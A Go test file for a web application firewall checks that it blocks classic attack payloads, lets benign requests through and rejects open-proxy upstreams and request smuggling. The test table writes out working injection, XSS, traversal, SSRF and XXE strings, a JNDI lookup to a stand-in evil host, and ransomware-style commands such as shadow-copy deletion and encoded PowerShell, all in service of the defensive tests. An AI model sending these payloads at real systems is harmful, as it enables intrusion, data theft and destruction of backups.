// STATUS: DIAMANT VGT SUPREME
package waf

import (
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestWAFBlocksOWASPAndKillerdomPayloads(t *testing.T) {
	eng, err := New(DefaultConfig(), nil)
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	if st := eng.Status(); st.Enabled || st.KillerdomRuleCount < 7 || st.RuleCount < 35 {
		t.Fatalf("unexpected initial status: %+v", st)
	}

	attacks := []struct {
		name string
		in   InspectInput
		want string
	}{
		{"sqli union", InspectInput{Method: "GET", URI: "/items?id=1+UNION+SELECT+username,password+FROM+users"}, "WAF.SQLI."},
		{"sqli comment evasion", InspectInput{Method: "GET", URI: "/items?id=1/**/OR/**/1=1"}, "WAF.SQLI."},
		{"xss script tag", InspectInput{Method: "GET", URI: "/search?q=%3Cscript%3Ealert(1)%3C/script%3E"}, "WAF.XSS."},
		{"xss double encoded", InspectInput{Method: "GET", URI: "/search?q=%253Cscript%253Ealert(1)%253C/script%253E"}, "WAF.XSS."},
		{"path traversal", InspectInput{Method: "GET", URI: "/files?p=../../etc/passwd"}, "WAF.PATH."},
		{"path traversal double encoded", InspectInput{Method: "GET", URI: "/files?p=%252e%252e%252f%252e%252e%252fwindows%252fwin.ini"}, "WAF.PATH."},
		{"cmd injection windows", InspectInput{Method: "GET", URI: "/ping?h=127.0.0.1;powershell.exe%20-c%20whoami"}, "WAF.CMD."},
		{"ssrf metadata", InspectInput{Method: "GET", URI: "/fetch?url=http://169.254.169.254/latest/meta-data/"}, "WAF.SSRF."},
		{"ssrf hex ip", InspectInput{Method: "GET", URI: "/fetch?url=http://0x7f000001/admin"}, "WAF.SSRF."},
		{"ssrf gopher", InspectInput{Method: "GET", URI: "/fetch?url=gopher://127.0.0.1:6379/"}, "WAF.SSRF."},
		{"xxe doctype", InspectInput{Method: "POST", URI: "/xml", Body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`}, "WAF.XXE."},
		{"ssti arithmetic", InspectInput{Method: "GET", URI: "/tpl?x={{7*7}}"}, "WAF.SSTI."},
		{"scanner .env", InspectInput{Method: "GET", URI: "/.env"}, "WAF.SCANNER."},
		{"scanner sqlmap ua", InspectInput{Method: "GET", URI: "/", Headers: map[string]string{"User-Agent": "sqlmap/1.7.2#stable"}}, "WAF.SCANNER."},
		{"killerdom jndi", InspectInput{Method: "GET", URI: "/", Headers: map[string]string{"User-Agent": "${jndi:ldap://evil.invalid/a}"}}, "WAF.KILLERDOM.KD-SIG-03"},
		{"killerdom vssadmin", InspectInput{Method: "POST", URI: "/run", Body: "vssadmin delete shadows /all /quiet"}, "WAF.KILLERDOM.KD-SIG-04"},
		{"killerdom certutil decode", InspectInput{Method: "POST", URI: "/run", Body: "certutil.exe -decode in.b64 out.exe"}, "WAF.KILLERDOM.KD-SIG-07"},
		{"killerdom ps encoded", InspectInput{Method: "POST", URI: "/run", Body: "powershell.exe -enc SQBFAFgA"}, "WAF.KILLERDOM.KD-SIG-01"},
	}

	for _, tc := range attacks {
		t.Run(tc.name, func(t *testing.T) {
			dec, err := eng.InspectInput(tc.in)
			if err != nil {
				t.Fatalf("InspectInput err: %v", err)
			}
			if !dec.Blocked || dec.Action != "BLOCK" {
				t.Fatalf("attack NOT blocked: action=%s score=%d findings=%+v", dec.Action, dec.Score, dec.Findings)
			}
			matchedPrefix := false
			for _, f := range dec.Findings {
				if strings.HasPrefix(f.RuleID, tc.want) {
					matchedPrefix = true
					break
				}
			}
			if !matchedPrefix {
				t.Fatalf("expected finding prefix %s, got %+v", tc.want, dec.Findings)
			}
		})
	}
}

func TestWAFBenignControlsZeroFalsePositive(t *testing.T) {
	eng, err := New(DefaultConfig(), nil)
	if err != nil {
		t.Fatal(err)
	}
	benign := []InspectInput{
		{Method: "GET", URI: "/"},
		{Method: "GET", URI: "/api/v1/products?page=2&sort=price"},
		{Method: "POST", URI: "/api/v1/notes", Headers: map[string]string{"Content-Type": "application/json"}, Body: `{"title":"Quarterly Report","body":"Please select a union contract from our archive for the team"}`},
		{Method: "GET", URI: "/docs/getting-started.html", Headers: map[string]string{"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}},
		{Method: "POST", URI: "/submit", Body: `name=Rene&city=Berlin&comment=Das+System+ist+schnell+und+sicher`},
	}
	for _, in := range benign {
		dec, err := eng.InspectInput(in)
		if err != nil {
			t.Fatalf("InspectInput err: %v", err)
		}
		if dec.Blocked {
			t.Fatalf("FALSE POSITIVE on benign %+v -> score=%d findings=%+v", in, dec.Score, dec.Findings)
		}
	}
}

func TestWAFReverseProxyAndUpstreamAllowlist(t *testing.T) {
	cfg := DefaultConfig()
	cfg.UpstreamURL = "http://evil-external.example.invalid:8080"
	if _, err := cfg.Validate(); err == nil {
		t.Fatal("non-allowlisted external upstream MUST be rejected (anti-SSRF/open-proxy)")
	}

	var receivedBody string
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		receivedBody = string(b)
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("backend-ok"))
	}))
	defer backend.Close()

	cfg = DefaultConfig()
	cfg.UpstreamURL = backend.URL
	cfg.ClientRateBurst = 5
	eng, err := New(cfg, nil)
	if err != nil {
		t.Fatal(err)
	}
	proxy := httptest.NewServer(eng.Handler(backend.Config.Handler))
	defer proxy.Close()

	// 1. Benign POST reaches backend with intact body.
	resp, err := http.Post(proxy.URL+"/hello", "application/json", strings.NewReader(`{"ok":true}`))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK || receivedBody != `{"ok":true}` {
		t.Fatalf("benign proxy failed: status=%d body=%q", resp.StatusCode, receivedBody)
	}

	// 2. Attack blocked with 403 before reaching backend.
	receivedBody = ""
	resp, err = http.Post(proxy.URL+"/search?q=<script>alert(1)</script>", "text/plain", bytes.NewBufferString("x"))
	if err != nil {
		t.Fatal(err)
	}
	var out map[string]any
	_ = json.NewDecoder(resp.Body).Decode(&out)
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden || receivedBody != "" {
		t.Fatalf("attack reached backend or wrong status: %d body=%q", resp.StatusCode, receivedBody)
	}

	// 3. CL+TE smuggling header rejected.
	req, _ := http.NewRequest("POST", proxy.URL+"/smuggle", strings.NewReader("0\r\n\r\n"))
	req.Header.Set("Content-Length", "5")
	req.Header.Set("Transfer-Encoding", "chunked")
	dec := eng.InspectHTTPRequest(req, []byte("0\r\n\r\n"))
	if !dec.Blocked {
		t.Fatal("CL+TE smuggling ambiguity must be blocked")
	}
}
